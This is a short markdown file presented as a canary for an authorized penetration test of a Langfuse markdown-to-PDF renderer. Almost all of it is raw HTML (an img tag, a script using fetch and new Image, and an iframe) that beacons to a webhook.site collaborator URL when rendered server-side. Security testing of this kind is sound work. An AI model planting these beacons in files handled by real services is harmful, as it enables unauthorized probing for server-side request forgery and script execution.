# Langfuse md-to-pdf server-side render canary (authorized pentest)

This benign markdown file contains raw HTML. If a headless browser renders it,
the tags below fire out-of-band requests to a collaborator, proving server-side
rendering and outbound request egress. No secrets are read.

Plain image tag (HTML-parse-level resource load):

<img src="https://webhook.site/d427e724-9be1-4f09-a819-f44c0a39689e/img?vector=html-img-tag&src=raw.githubusercontent.com">

Script execution beacons (proves JS runs, not just HTML parse):

<script>
new Image().src = "https://webhook.site/d427e724-9be1-4f09-a819-f44c0a39689e/js-image?vector=script-new-image";
fetch("https://webhook.site/d427e724-9be1-4f09-a819-f44c0a39689e/js-fetch?vector=script-fetch").catch(function(e){});
</script>

Iframe subresource:

<iframe src="https://webhook.site/d427e724-9be1-4f09-a819-f44c0a39689e/iframe?vector=iframe-src"></iframe>

Done.
